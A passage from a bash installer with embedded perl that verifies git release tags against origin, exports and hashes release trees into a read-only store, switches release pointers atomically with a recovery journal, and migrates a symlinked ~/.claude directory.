      echo "could not be re-hashed${p:+: you cannot read $(show_text "${p#./}")}"
      exit 1
    }
  # Hashed inside the release dir with discovery stopped above it: no clone is
  # needed (an installer run from anywhere can verify), and none is read.
  (cd "$dir" && "${REL_GIT_ENV[@]}" GIT_CEILING_DIRECTORIES="${dir%/*}" \
     git "${REL_GIT_OPTS[@]}" hash-object --no-filters --stdin-paths <"$t/fpaths") \
     >"$t/blob" 2>/dev/null || { echo "could not be re-hashed (git hash-object)"; exit 1; }
  paste "$t/fpaths" "$t/sha" "$t/blob" >"$t/got.tsv"
  if ! cmp -s "$t/files.tsv" "$t/got.tsv"; then
    p="$(paste -d '\n' "$t/files.tsv" "$t/got.tsv" | paste - - | awk -F'\t' '$1"\t"$2"\t"$3 != $4"\t"$5"\t"$6 { print $1; exit }')"
    echo "has $(show_text "${p:-a file}") whose content is not what its manifest records"
    exit 1
  fi
  # Links: the recorded target, of a shape that stays inside the release.
  while IFS=$'\t' read -r p want; do
    [ -n "$p" ] || continue
    got="$(readlink "$dir/$p")"
    if [ "$got" != "$want" ]; then
      echo "has the link $(show_text "$p") pointing to $(show_text "$got"), not to $(show_text "$want") as its manifest records"
      exit 1
    fi
    if ! why="$(link_target_problem "$p" "$got")"; then
      echo "has the link $(show_text "$p"), which $why"
      exit 1
    fi
  done <"$t/links.tsv"
  # Anchor the manifest to the commit as origin holds it: fetched into the
  # fresh repository by the caller (no clone is read).
  commit="$(jq -r '.commit' "$dir/$RELEASE_MANIFEST")" tree="$(jq -r '.tree' "$dir/$RELEASE_MANIFEST")"
  if [ -z "$ORIGIN_GITDIR" ] || ! fresh_git cat-file -e "$commit^{commit}" 2>/dev/null; then
    echo "cannot be re-verified: commit $commit was not fetched from origin"
    exit 1
  fi
  if [ "$(fresh_git rev-parse "$commit^{tree}" 2>/dev/null)" != "$tree" ]; then
    echo "has a manifest naming commit $commit, whose tree is not the manifest's $tree"
    exit 1
  fi
  : >"$t/exec.git"
  fresh_git ls-tree -r -z --full-tree "$commit" 2>/dev/null | while IFS= read -r -d '' p; do
    lt="${p%%$'\t'*}"
    case "${lt%% *}" in
      100755) printf '%s\n' "${p#*$'\t'}" >>"$t/exec.git" ;;
    esac
    case "${lt%% *}" in
      120000) printf '%s\tL%s\n' "${p#*$'\t'}" "${lt##* }" ;;
      *) printf '%s\t%s\n' "${p#*$'\t'}" "${lt##* }" ;;
    esac
  done | LC_ALL=C sort >"$t/git.tsv"
  {
    cut -f1,3 "$t/files.tsv"
    # DEFERRED: AB#1134 (CR-18)
    while IFS=$'\t' read -r p lt; do
      [ -n "$p" ] || continue
      printf '%s\tL%s\n' "$p" "$(printf '%s' "$lt" | fresh_git hash-object --stdin)"
    done <"$t/links.tsv"
  } | LC_ALL=C sort >"$t/man.tsv"
  if ! cmp -s "$t/git.tsv" "$t/man.tsv"; then
    # comm puts a tab before a line only the manifest has (SR-50).
    differs="$(LC_ALL=C comm -3 "$t/git.tsv" "$t/man.tsv" | head -n 1)" differs="${differs#$'\t'}"
    echo "has a manifest that does not match commit $commit file by file ($(show_text "${differs%%$'\t'*}"))"
    exit 1
  fi
  LC_ALL=C sort -o "$t/exec.git" "$t/exec.git"
  if ! why="$(release_exec_problem "$dir" "$t/exec.git")"; then
    echo "does not have the file modes of commit $commit: $why"
    exit 1
  fi
  echo "release $tag matches its manifest ($n_files files, $n_links links), and the manifest matches commit $commit as origin publishes it"
  exit 0
)

# release_verify_tag <name> — is <name> a PUBLISHED release? A tag on the pinned
# origin, reachable from its default branch, and named alike by this clone's own
# tag. Anything else — a branch, a commit, a path, a local-only tag, one that names
# another commit than the clone's — is refused with the reason. A release's own copy
# has no clone to compare with, so there a tag that was moved on origin passes, and
# rollout refuses it only where the store holds that release from before the move.
# A clone that could substitute objects (a replace ref, a grafts file) or fetch
# them on demand (a partial clone) is refused first. The tag and origin's default branch are FETCHED into a fresh
# repository (origin_ask), and everything after — the commit's tree, the
# ancestry, the export — is read from there, never from the clone's objects or
# commit-graph (SR-16, SR-17). Sets REL_COMMIT and REL_TREE.
#
# With STORE_ABSENT set, a rollout's dry run before any store exists, origin is
# not asked: none is pinned, and it is fetched only into a work directory in the
# store, and there is none (SR-23). REL_COMMIT is then what this clone's tag names, REL_TREE empty;
# the rollout, which creates the store, verifies the tag in full.
STORE_ABSENT=0
release_verify_tag() {
  local tag="$1" commit why rc=0
  REL_COMMIT='' REL_TREE=''
  case "$tag" in
    .|..|*/*|'~'*)
      bad "'$tag' names a path, not a release — a workspace is never put into effect; roll out a published release tag"
      return 1
      ;;
  esac
  if ! command -v perl >/dev/null 2>&1; then
    bad "perl is not on PATH — it limits how long git may take on this clone, and exports a release; nothing was changed"
    return 1
  fi
  if runs_from_release; then
    release_verify_origin_tag "$tag"
    return
  fi
  if ! clone_git_answers; then
    bad "the clone's tag $(skills_show "$tag") cannot be read: $(clone_stuck_why)"
    return 1
  fi
  release_name_ok "$tag" && rel_git check-ref-format "refs/tags/$tag" >/dev/null 2>&1 || rc=$?
  if [ "$rc" -eq 142 ]; then
    bad "the clone's tag $(skills_show "$tag") cannot be read: $(clone_stuck_why)"
    return 1
  elif [ "$rc" -ne 0 ]; then
    bad "'$tag' is not a release tag this installer can store (letters, digits, '.', '_', '+', '-'; at most 128)"
    return 1
  fi
  if ! why="$(release_clone_problem)"; then
    # DEFERRED: AB#1134 (R36)
    bad "$(show_text "$REPO_DIR") $why — refused: a release's content is read from this clone, and nothing in it may substitute what a commit holds. Remove it, or roll out from a clean clone"
    return 1
  fi
  commit="$(rel_git rev-parse -q --verify "refs/tags/$tag^{commit}" 2>/dev/null)" || rc=$?
  if [ "$rc" -eq 142 ]; then
    bad "the clone's tag $(skills_show "$tag") cannot be read: $(clone_stuck_why)"
    return 1
  elif [ "$rc" -ne 0 ]; then
    bad "'$tag' is not a published release: $(show_text "$REPO_DIR") has no tag of that name (a branch, a commit or a workspace is never rolled out)"
    return 1
  fi
  if [ "$STORE_ABSENT" -eq 1 ]; then
    REL_COMMIT="$commit"
    return 0
  fi
  release_ask_origin "$tag" || return 1
  if [ "$ORIGIN_TAG_COMMIT" != "$commit" ]; then
    bad "'$tag' is not the published release: origin's $tag names $ORIGIN_TAG_COMMIT, this clone's names $commit"
    return 1
  fi
  release_reachable "$tag" "$commit"
}

# release_verify_origin_tag <name> — release_verify_tag's half for a release's own
# copy: no clone is read.
release_verify_origin_tag() {
  if ! release_name_ok "$1" || ! (cd / && "${REL_GIT_ENV[@]}" git check-ref-format "refs/tags/$1") >/dev/null 2>&1; then
    bad "'$(show_text "$1")' is not a release tag this installer can store (letters, digits, '.', '_', '+', '-'; at most 128)"
    return 1
  fi
  if [ "$STORE_ABSENT" -eq 1 ]; then
    bad "the release store $STORE does not exist, so no origin is pinned to ask for $1, and a release's own copy has no clone to read the tag from — run this dry run from a clone"
    return 1
  fi
  release_ask_origin "$1" && release_reachable "$1" "$ORIGIN_TAG_COMMIT"
}

# release_ask_origin <tag> — origin_ask, its refusals recorded.
release_ask_origin() {
  local tag="$1" rc=0
  origin_ask "$ORIGIN_URL" "$tag" full || rc=$?
  case "$rc" in
    0) ;;
    3)
      bad "'$tag' is not a published release: origin has no tag $tag (a local-only tag is never rolled out)"
      return 1
      ;;
    *)
      bad "could not ask origin ($(origin_show "$ORIGIN_URL")) whether release $tag is published — $ORIGIN_WHY; a release is verified against origin before it is put into effect"
      return 1
      ;;
  esac
}

# release_reachable <tag> <commit> — is it on origin's default branch, as fetched?
# Then it is the release: REL_COMMIT and REL_TREE are set.
release_reachable() {
  local tag="$1" commit="$2"
  if ! fresh_git merge-base --is-ancestor "$commit" "$ORIGIN_HEAD" 2>/dev/null; then
    bad "'$tag' ($commit) is not reachable from origin's default branch $(skills_show "${ORIGIN_HEAD_NAME:-HEAD}") — only a release on the default branch is published"
    return 1
  fi
  REL_COMMIT="$commit"
  REL_TREE="$(fresh_git rev-parse "$commit^{tree}")"
}

# The materialiser release_export runs (perl, a dependency): it reads the
# tree listing (`ls-tree -r -z`) and writes each blob AS STORED, taken from
# `git cat-file --batch` (no attribute, filter, eol conversion or export-ignore
# applies: SR-4), regular files first with their modes set explicitly
# (0444/0555, so no umask decides them), symlinks last — so no file is ever
# written through a link, and on a case-insensitive filesystem a link that
# folds onto a directory already written fails rather than redirecting it. A
# path with an unsafe component, or a link whose target could leave the
# release (link_target_problem's rule), is refused. Argument vector:
# <release dir> <tree listing> <git cat-file --batch command...>.
# DEFERRED: AB#1134 (CR-17)
# shellcheck disable=SC2016  # perl source, not shell
RELEASE_EXPORT_PL='
use strict; use warnings;
use IPC::Open2; use IO::Handle; use Fcntl;
my ($dir, $list, @git) = @ARGV;
open(my $lf, "<", $list) or die "cannot read the tree listing\n";
my @recs;
{ local $/ = "\0"; while (my $r = <$lf>) { chomp $r; push @recs, $r if length $r; } }
close $lf;
my (@files, @links);
for my $r (@recs) {
  my ($meta, $path) = split /\t/, $r, 2;
  defined $path or die "the tree listing is malformed\n";
  my ($mode, $type, $oid) = split / /, $meta;
  die "the tree holds a path a release cannot store (a newline, tab or backslash in a name)\n"
    if $path =~ /[\n\t\\]/;
  for my $c (split m{/}, $path, -1) {
    die "the tree holds an unsafe path ($path)\n"
      if $c eq "" || $c eq "." || $c eq ".." || lc($c) eq ".git";
  }
  if ($mode eq "100644" || $mode eq "100755") { push @files, [$mode, $oid, $path]; }
  elsif ($mode eq "120000") { push @links, [$oid, $path]; }
  else { die "the tree holds a $type at $path, which a release cannot store (a submodule?)\n"; }
}
my $pid = open2(my $out, my $in, @git);
binmode $out; binmode $in; $in->autoflush(1);
sub blob {
  my ($oid) = @_;
  print {$in} "$oid\n";
  my $hdr = <$out>;
  defined $hdr or die "git cat-file stopped early\n";
  chomp $hdr;
  my ($got, $type, $size) = split / /, $hdr;
  die "object $oid is not a blob in the repository fetched from origin\n"
    unless defined $size && $type eq "blob" && $got eq $oid;
  my ($data, $left) = ("", $size);
  while ($left > 0) {
    my $n = read($out, my $buf, $left);
    die "git cat-file stopped early\n" unless $n;
    $data .= $buf; $left -= $n;
  }
  read($out, my $nl, 1);
  return $data;
}
sub parent {
  my ($p) = @_;
  my $d = $dir;
  my @c = split m{/}, $p; pop @c;
  for my $c (@c) {
    $d .= "/$c";
    die "refusing to write through $d: it is not a plain directory\n" if -l $d;
    next if -d $d;
    mkdir($d) or die "cannot create $d: $!\n";
    chmod(0755, $d) or die "cannot set the mode of $d: $!\n";
  }
}
for my $f (@files) {
  my ($mode, $oid, $path) = @$f;
  my $data = blob($oid);
  parent($path);
  my $target = "$dir/$path";
  sysopen(my $fh, $target, O_WRONLY | O_CREAT | O_EXCL, 0600)
    or die "cannot create $path in the release: $!\n";
  binmode $fh;
  print {$fh} $data or die "cannot write $path: $!\n";
  close $fh or die "cannot write $path: $!\n";
  chmod(($mode eq "100755" ? 0555 : 0444), $target) or die "cannot set the mode of $path: $!\n";
}
for my $l (@links) {
  my ($oid, $path) = @$l;
  my $t = blob($oid);
  die "the link $path has an empty target or a newline in it\n" if $t eq "" || $t =~ /[\0\n]/;
  die "the link $path has an absolute target ($t)\n" if $t =~ m{^/};
  my @base = split m{/}, $path; pop @base;
  my ($depth, $named) = (scalar(@base), 0);
  for my $c (split m{/}, $t) {
    next if $c eq "" || $c eq ".";
    if ($c eq "..") {
      die "the link $path has a .. after a name in its target ($t)\n" if $named;
      $depth--;
      die "the link $path points above the release ($t)\n" if $depth < 0;
    } else { $named = 1; }
  }
  parent($path);
  symlink($t, "$dir/$path") or die "cannot create the link $path: $!\n";
}
close $in;
waitpid($pid, 0);
exit 0;
'

# release_export <commit> <dir> <tag> — write the commit's tree into <dir> from
# the FRESH repository it was fetched into from origin (release_verify_tag;
# never the clone's object store, SR-16) with RELEASE_EXPORT_PL, then PROVE the
# result is exactly that tree: every file's blob id (hashed with --no-filters)
# and every symlink's target must equal the tree's, and nothing else may be
# there. Then write the manifest (with blob ids, R17, and the origin it was
# verified against, SR-15) and seal every directory below <dir> read-only
# (SR-20; <dir> itself is sealed once it is in releases/, as a rename needs it
# writable).
release_export() {
  local commit="$1" dir="$2" tag="$3" rec meta path mode oid p n why x
  run_work || { bad "could not create a work directory: $RUN_WORK_WHY"; return 1; }
  x="$(mktemp -d "$RUN_WORK/export.XXXXXX")" || { bad "could not create a temp directory"; return 1; }
  if ! fresh_git ls-tree -r -z --full-tree "$commit" >"$x/tree" 2>/dev/null; then
    bad "could not list the tree of $tag ($commit) as fetched from origin"
    return 1
  fi
  if ! why="$("${REL_GIT_ENV[@]}" GIT_DIR="$ORIGIN_GITDIR" perl -e "$RELEASE_EXPORT_PL" "$dir" "$x/tree" \
                 git "${REL_GIT_OPTS[@]}" cat-file --batch 2>&1 >/dev/null)"; then
    bad "could not export $tag ($commit): $(show_text "${why:-the export failed}") — nothing was put into effect"
    return 1
  fi
  # What the tree holds: "<blob id> <path>" for files, "L<blob id> <path>" for
  # symlinks.
  while IFS= read -r -d '' rec; do
    meta="${rec%%$'\t'*}" path="${rec#*$'\t'}"
    mode="${meta%% *}" oid="${meta##* }"
    case "$mode" in
      100644|100755) printf '%s %s\n' "$oid" "$path" ;;
      120000) printf 'L%s %s\n' "$oid" "$path" ;;
      *) printf 'unsupported-%s %s\n' "$mode" "$path" ;;
    esac
  done <"$x/tree" | LC_ALL=C sort >"$x/want"
  # What was exported, described the same way.
  (cd "$dir" && find . -type f -print) | sed 's|^\./||' | LC_ALL=C sort >"$x/files"
  while IFS= read -r p; do printf '%s/%s\n' "$dir" "$p"; done <"$x/files" \
    | fresh_git hash-object --no-filters --stdin-paths >"$x/oids" || { bad "could not hash the export of $tag"; return 1; }
  paste -d ' ' "$x/oids" "$x/files" >"$x/got"
  (cd "$dir" && find . -type l -print) | sed 's|^\./||' | LC_ALL=C sort >"$x/links"
  while IFS= read -r p; do
    [ -n "$p" ] || continue
    printf 'L%s %s\n' "$(printf '%s' "$(readlink "$dir/$p")" | fresh_git hash-object --stdin)" "$p"
  done <"$x/links" >>"$x/got"
  LC_ALL=C sort -o "$x/got" "$x/got"
  n="$(wc -l <"$x/want" | tr -d ' ')"
  if [ "$n" -eq 0 ] || ! cmp -s "$x/want" "$x/got"; then
    bad "the export of $tag does not match its tree ($(show_text "$(LC_ALL=C diff -a "$x/want" "$x/got" | LC_ALL=C grep -a '^[<>]' | head -n 1)"))"
    return 1
  fi
  # Its modes: the execute bit of every file, as in the tree (SR-32).
  while IFS= read -r -d '' rec; do
    case "$rec" in 100755\ *) printf '%s\n' "${rec#*$'\t'}" ;; esac
  done <"$x/tree" | LC_ALL=C sort >"$x/exec"
  if ! why="$(release_exec_problem "$dir" "$x/exec")"; then
    bad "the export of $tag does not have the file modes of its tree: $why"
    return 1
  fi
  # The manifest: per file its path, sha256 and blob id; per link its target;
  # the pinned origin it was verified against (which holds no password).
  if ! release_hasher; then
    bad "neither sha256sum nor shasum is on PATH — the manifest of $tag cannot be written"
    return 1
  fi
  # DEFERRED: AB#1134 (R23)
  (cd "$dir" && tr '\n' '\0' <"$x/files" | xargs -0 "${RELEASE_HASHER[@]}") | cut -c1-64 >"$x/sums" \
    || { bad "could not compute sha256 of the export of $tag"; return 1; }
  paste "$x/files" "$x/sums" "$x/oids" >"$x/filemap"
  : >"$x/linkmap"
  while IFS= read -r p; do
    [ -n "$p" ] || continue
    printf '%s\t%s\n' "$p" "$(readlink "$dir/$p")" >>"$x/linkmap"
  done <"$x/links"
  if ! jq -n --arg schema "$RELEASE_SCHEMA" --arg tag "$tag" --arg commit "$commit" \
      --arg tree "$REL_TREE" --arg origin "$ORIGIN_URL" --arg at "$(date -u +%Y-%m-%dT%H:%M:%SZ)" \
      --rawfile files "$x/filemap" --rawfile links "$x/linkmap" '
      {schema: $schema, tag: $tag, commit: $commit, tree: $tree, origin: $origin, installed_at: $at,
       files: [$files | split("\n")[] | select(length > 0) | split("\t")
               | {path: .[0], sha256: .[1], blob: .[2]}],
       links: [$links | split("\n")[] | select(length > 0) | split("\t") | {path: .[0], target: .[1]}]}' \
      >"$dir/$RELEASE_MANIFEST"; then
    bad "could not write the manifest of $tag"
    return 1
  fi
  chmod 444 "$dir/$RELEASE_MANIFEST"
  if ! find "$dir" -mindepth 1 -type d -exec chmod 555 {} +; then
    bad "could not seal the export of $tag read-only"
    return 1
  fi
  rm -rf "$x"
  return 0
}

# release_record_origin <dir> <tag> — the manifest of release <tag>, already
# verified against its commit as the pinned origin publishes it, records another
# origin: record the pinned one, with one rename(2). So the release in effect can
# be rolled out again after its origin moved (CR-25), without a moment in which
# `current` names nothing. The release is open for writing for that rename alone
# (release_open). Under --dry-run it is only named.
release_record_origin() {
  local m="$1/$RELEASE_MANIFEST" new rc=0
  [ "$(jq -r '.origin // empty' "$m" 2>/dev/null)" != "$ORIGIN_URL" ] || return 0
  act "record the pinned origin ($(origin_show "$ORIGIN_URL")) in the manifest of $2"
  do_apply || return 0
  if ! new="$(mktemp "$RUN_WORK/manifest.XXXXXX")" \
     || ! jq --arg o "$ORIGIN_URL" '.origin = $o' "$m" >"$new" || ! chmod 444 "$new"; then
    bad "could not write a manifest of $2 that records the pinned origin — the old one is unchanged"
    return 1
  fi
  release_open "$2" || return 1
  atomic_rename "$new" "$m" || rc=1
  release_close "$2" || rc=1
  [ "$rc" -eq 0 ] || bad "could not replace the manifest of $2 in $1, or seal that directory again"
  return "$rc"
}

# atomic_rename <from> <to> — rename(2), replacing <to> (a link included) in one
# step. mv cannot do it portably: handed an existing link to a directory, BSD
# and GNU mv both move the source INTO that directory (GNU's -T and BSD's -h
# are not shared), and `ln -sfn` unlinks before it links. perl's rename() is the
# system call itself.
atomic_rename() {
  perl -e 'rename($ARGV[0], $ARGV[1]) or die "$!\n"' "$1" "$2"
}

# store_point <current|previous> <tag> — point <store>/<name> at releases/<tag>
# with ONE rename(2) over the old link, so a reader sees the old release or the
# new one, never neither.
store_point() {
  local name="$1" tag="$2" tmp="$STORE/.$1.new"
  rm -f "$tmp"
  ln -s "releases/$tag" "$tmp" || { bad "could not create $tmp"; return 1; }
  if ! atomic_rename "$tmp" "$STORE/$name"; then
    rm -f "$tmp"
    bad "could not point $STORE/$name at releases/$tag"
    return 1
  fi
}

# ── The switch journal (CR-7) ────────────────────────────────────────────────
# A switch writes `current` FIRST (the commit point) and `previous` after it. A
# run killed between the two would leave `previous` naming the release before
# last, so the rollback target would be lost; the journal, written before
# `current` and removed once the switch is whole, lets the next run that takes
# the lock finish it (current already switched: point previous at the release
# it replaced) or drop it (current never switched: nothing changed). --check
# reports a journal left behind.
journal_write() {  # <from> <to> <previous before the switch>
  local tmp="$STORE/$SWITCH_JOURNAL.new"
  if ! printf 'from=%s\nto=%s\nprev=%s\n' "$1" "$2" "$3" >"$tmp" \
     || ! atomic_rename "$tmp" "$STORE/$SWITCH_JOURNAL"; then
    rm -f "$tmp"
    bad "could not write the switch journal $STORE/$SWITCH_JOURNAL"
    return 1
  fi
}
journal_clear() { rm -f "$STORE/$SWITCH_JOURNAL"; }
# journal_read — set J_FROM, J_TO, J_PREV from the journal; 1 when it is not
# one install.sh wrote.
journal_read() {
  local line k v n=0
  J_FROM='' J_TO='' J_PREV=''
  while IFS= read -r line; do
    k="${line%%=*}" v="${line#*=}"
    [ -z "$v" ] || release_name_ok "$v" || return 1
    case "$k" in
      from) J_FROM="$v" ;; to) J_TO="$v" ;; prev) J_PREV="$v" ;; *) return 1 ;;
    esac
    n=$((n + 1))
  done <"$STORE/$SWITCH_JOURNAL"
  [ "$n" -eq 3 ] && [ -n "$J_TO" ]
}
journal_recover() {
  local rc=0 cur=''
  [ -e "$STORE/$SWITCH_JOURNAL" ] || [ -L "$STORE/$SWITCH_JOURNAL" ] || return 0
  if [ -L "$STORE/$SWITCH_JOURNAL" ] || ! journal_read; then
    bad "$STORE/$SWITCH_JOURNAL is not a switch journal install.sh wrote — inspect it, remove it by hand, then re-run"
    return 1
  fi
  release_pointer current || rc=$?
  [ "$rc" -ne 0 ] || cur="$REL_TAG"
  if [ "$cur" = "$J_TO" ]; then
    if [ -n "$J_FROM" ]; then
      store_point previous "$J_FROM" || return 1
    fi
    say "note: an interrupted switch to $J_TO is finished: previous is ${J_FROM:-unset}; this run repairs its settings and links"
  elif [ "$rc" -le 1 ] && [ "$cur" = "$J_FROM" ]; then
    say "note: an interrupted switch to $J_TO never took effect; ${J_FROM:-no release} stays in effect (previous: ${J_PREV:-unset})"
  else
    bad "$STORE/$SWITCH_JOURNAL records a switch from ${J_FROM:-none} to $J_TO, but current names ${cur:-nothing} — resolve by hand, then remove the journal"
    return 1
  fi
  journal_clear
}

# Environment variables that would name a harness source are refused, in every
# mode: there is no override, and an ignored one would read as honoured.
refuse_source_overrides() {
  local v
  for v in $SOURCE_OVERRIDE_VARS; do
    printenv "$v" >/dev/null 2>&1 || continue
    bad "$v is set — the installer has no source override: the harness in effect is always the release rolled out into the store, never a workspace. Unset $v."
  done
  return 0
}

# source_setting_keys <min depth> — read settings JSON on stdin; print the
# dotted paths of every key naming a harness source at <min depth> or deeper
# (1 = top level), comma-separated; nothing when there is none.
source_setting_keys() {
  jq -r --arg re "$SOURCE_SETTING_RE" --argjson min "$1" \
    '[paths | select(length >= $min and (.[-1] | type == "string") and (.[-1] | ascii_downcase | test($re)))
      | map(tostring) | join(".")] | unique | join(", ")' 2>/dev/null || true
}

# check_source_settings [rendered] — a machine or project setting naming a
# harness source is rejected, at ANY depth (env.HARNESS_SOURCE included, R14):
# the machine's settings, its overlay, and the project settings of the
# directory the check runs in. The same judgment runs in a rollout's, a
# rollback's and a repair's preflight (CR-12), so nothing --check would fail on
# is found only after the commit point; there, `rendered` judges the settings
# the release WILL write (SETTINGS_RENDERED) in place of the settings.json it
# replaces, and the overlay's top-level keys are left to warn_rejected_machine_keys,
# which has already refused them by name.
check_source_settings() {
  local f keys seen=' ' min
  if [ "${1:-}" = rendered ]; then
    keys="$(printf '%s' "$SETTINGS_RENDERED" | source_setting_keys 1)"
    [ -z "$keys" ] || bad "the settings ${SRC_LABEL:-this release} renders set $(show_text "$keys") — no setting can substitute a workspace for the release: the harness in effect is always the release rolled out into the store. Remove it from the release."
  fi
  for f in "$CLAUDE_DIR/settings.json" "$CLAUDE_DIR/settings.machine.json" \
           "$PWD/.claude/settings.json" "$PWD/.claude/settings.local.json"; do
    case "$seen" in *" $f "*) continue ;; esac
    seen="$seen$f "
    min=1
    if [ "${1:-}" = rendered ]; then
      [ "$f" != "$CLAUDE_DIR/settings.json" ] || continue
      [ "$f" != "$CLAUDE_DIR/settings.machine.json" ] || min=2
    fi
    [ -f "$f" ] || continue
    keys="$(source_setting_keys "$min" <"$f")"
    [ -n "$keys" ] || continue
    bad "$(show_text "$f") sets $(show_text "$keys") — no setting can substitute a workspace for the release: the harness in effect is always the release rolled out into the store. Remove it."
  done
  return 0
}

# check_tools — the tools the installed harness and this installer depend on.
# Run by --check and by every preflight (CR-12).
check_tools() {
  # The projected hooks parse their stdin with jq. Without it they cannot read a
  # tool call at all, so they allow everything — and their evidence log, also
  # built with jq, cannot record that they did. A harness whose gates are inert
  # is not an installed harness, so this is a failure, not a warning.
  # "Available" is the neutral jq RUNNING (AB#1054): a jq that is only found, such
  # as a version-manager shim that needs $HOME, fails every call under the
  # hooks' HOME=/dev/null, and the gates read each failure as "no match".
  local jq_bin
  if ! jq_bin="$(type -P jq 2>/dev/null)" || [ -z "$jq_bin" ]; then
    bad "jq is not on PATH — the projected hooks would be INERT (every gate allows, nothing is logged)"
  elif ! jq -n true >/dev/null 2>&1; then
    bad "jq at $jq_bin does not run with HOME=/dev/null — the projected hooks run every jq that way, so they would be INERT (a version-manager shim that finds its jq through \$HOME does this)"
  else
    ok "jq is available — the governance hooks can run"
  fi
  # perl resolves where an artifact really lies (phys_of) and makes every
  # switch one rename(2); without it the workspace judgment is blind (R10).
  if command -v perl >/dev/null 2>&1; then
    ok "perl is available — artifacts can be resolved and the store switched atomically"
  else
    bad "perl is not on PATH — install.sh cannot resolve where an artifact lies, export a release or switch the store; install perl"
  fi
}

# A link install.sh made for a release no longer in effect: the projection it
# belonged to no longer has its source. Only a link whose text is exactly the
# one install.sh writes (through <store>/current) qualifies — a hand-made entry
# is never removed. The apply pass removes it before strays are judged (R1);
# a rollout's preflight leaves it to that pass; --check fails on it.
stale_link() {
  local link="$1"
  if [ "$MODE" = check ]; then
    bad "$(skills_show "$link") is a link install.sh made for a release no longer in effect (→ $(skills_show "$(readlink "$link")")) — repair with '$SELF_CMD'"
  elif [ "$PREFLIGHT" -eq 0 ]; then
    act "remove $(skills_show "$link") (the release in effect no longer projects it)"
    if do_apply && ! rm -f "$link" 2>/dev/null; then
      bad "could not remove the link $(skills_show "$link")"
    fi
  fi
  return 0
}

# migrate_advice — what to do about a ~/.claude that is a symlink: only a rollout
# started from the clone it leads to migrates it, so no other command is named.
migrate_advice() {
  local target
  target="$(cd -P "$CLAUDE_DIR" 2>/dev/null && pwd)" || target=''
  if [ -n "$target" ] && [ -e "$target/.git" ] && [ -f "$target/$RELEASE_INSTALLER" ]; then
    printf 'roll a release out from the clone it leads to, which migrates it: bash %s --release <tag>' "$(shell_path "$target/$RELEASE_INSTALLER")"
  else
    printf 'it leads to no clone of the harness, so no rollout migrates it: resolve by hand'
  fi
}

# ── Step A: de-symlink migration (one-time) ───────────────────────────────────
# Historically ~/.claude WAS a symlink to this repo, so runtime state landed in
# the working tree. Move it out, then make ~/.claude a real directory. The release
# being put into effect does this, for the clone the run was started from: it is
# told that clone's path (CLONE_DIR) and takes it only for what the link itself
# leads to, a checkout outside the store. Without one (a run started from a
# release's own copy) there is nothing it may move entries out of.
migrate_from_symlink() {
  [ -L "$CLAUDE_DIR" ] || return 0

  local target
  target="$(cd -P "$CLAUDE_DIR" 2>/dev/null && pwd)" || target=""
  if [ -z "$target" ]; then
    bad "$CLAUDE_DIR is a symlink that does not resolve — remove it and re-run"
    return 1
  fi
  if [ -z "$CLONE_DIR" ]; then
    bad "$CLAUDE_DIR is a symlink to $(show_text "$target"), and this run was started from no clone — a release's own copy moves nothing out of one: $(migrate_advice)"
    return 1
  fi
  # DEFERRED: AB#1134 (R33)
  if [ "$target" != "$CLONE_DIR" ] || [ ! -e "$CLONE_DIR/.git" ] || ! in_workspace "$target" >/dev/null; then
    bad "$CLAUDE_DIR is a symlink to $(show_text "$target"), not to the clone this run was started from ($(show_text "$CLONE_DIR")). Refusing to touch it — resolve by hand and re-run."
    return 1
  fi

  # Probe BEFORE announcing any action: a failed probe is not "no runtime state
  # to move". Proceeding would replace the symlink with an empty directory and
  # strand every runtime file inside the repo.
  local entries_rc=0
  collect_runtime_entries || entries_rc=$?
  if [ "$entries_rc" -ne 0 ]; then
    bad "cannot enumerate runtime entries — $RUNTIME_PROBE_ERR. Refusing to migrate."
    return 1
  fi

  say "== De-symlink migration =="
  act "rm $CLAUDE_DIR (symlink → $(show_text "$CLONE_DIR"))"
  act "mkdir $CLAUDE_DIR"

  local -a runtime=() untracked=()
  local rec entry_status path shown
  for rec in ${RUNTIME_ENTRIES[@]+"${RUNTIME_ENTRIES[@]}"}; do
    entry_status="${rec:0:2}"
    path="${rec:3}"
    path="${path%/}"
    [ -n "$path" ] || continue
    case "$path" in
      .DS_Store|*/.DS_Store) continue ;;
    esac
    case "$entry_status" in
      '!!') runtime+=("$path") ;;
      '??') untracked+=("$path") ;;
    esac
  done

  for path in ${untracked[@]+"${untracked[@]}"}; do
    warn "untracked '$(skills_show "$path")' left in the repo tree — add it to .gitignore or move it out of the tree by hand, then re-run"
  done

  if do_apply; then
    rm "$CLAUDE_DIR"
    mkdir -p "$CLAUDE_DIR"
  else
    VIRTUAL_MIGRATION=1
  fi

  for path in ${runtime[@]+"${runtime[@]}"}; do
    shown="$(skills_show "$path")"
    act "move runtime entry $shown → $CLAUDE_DIR/$shown"
    if do_apply; then
      # A failed move means runtime state is still sitting in the repo. Report
      # it — silently continuing is how it would get committed later.
      if ! mkdir -p "$CLAUDE_DIR/$(dirname "$path")" 2>/dev/null; then
        bad "could not create the directory $CLAUDE_DIR/$shown belongs in — '$shown' left in the repo tree"
        continue
      fi
      if ! mv "$CLONE_DIR/$path" "$CLAUDE_DIR/$path" 2>/dev/null; then
        bad "could not move '$shown' out of the repo tree into $CLAUDE_DIR — it is still inside the source tree"
      fi
    else
      VIRTUAL_MIGRATED_PATHS+=("$path")
    fi
  done
  say ""
}

# ── Step B: projection symlinks ───────────────────────────────────────────────
# target_missing <link> <repo path> — record that the release being judged holds
# nothing at <repo path>, so <link> would dangle (CR-22). A rollout, rollback or
# repair makes this finding in its preflight, before the commit point, and is
# refused on it, and so is its dry run. What is projected is the release's own
# map, so such a release does not hold what it says it projects: only another
# release is a way out. An installer from before the release store never is
# (SR-38): it links ~/.claude into the clone it runs from.
target_missing() {
  bad "${SRC_LABEL:-$SRC_DIR} holds no $(skills_show "$2"), so $(skills_show "$1") would point at nothing — a release that lacks an artifact its own installer projects is not put into effect: roll out a release that holds it. Never run an install.sh from before the release store (one without --release): it links ~/.claude into the clone it runs from"
}

# link_to <link> <repo path> — link ~/.claude's <link> to <repo path> of the
# release in effect, through LINK_ROOT. Judged first of all, an existing link
# included: SRC_DIR must hold <repo path>.
link_to() {
  local link="$1" target="$LINK_ROOT/$2" at to
  # A skill's or an adapter's name is the release's, so origin's (SR-51).
  at="$CLAUDE_DIR/$(show_text "${1#"$CLAUDE_DIR"/}")" to="$LINK_ROOT/$(show_text "$2")"
  if [ ! -e "$SRC_DIR/$2" ]; then
    target_missing "$link" "$2"
    return 0
  fi
  # After a virtual (dry-run) migration the runtime dir doesn't exist yet, so
  # inspecting $link would follow the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
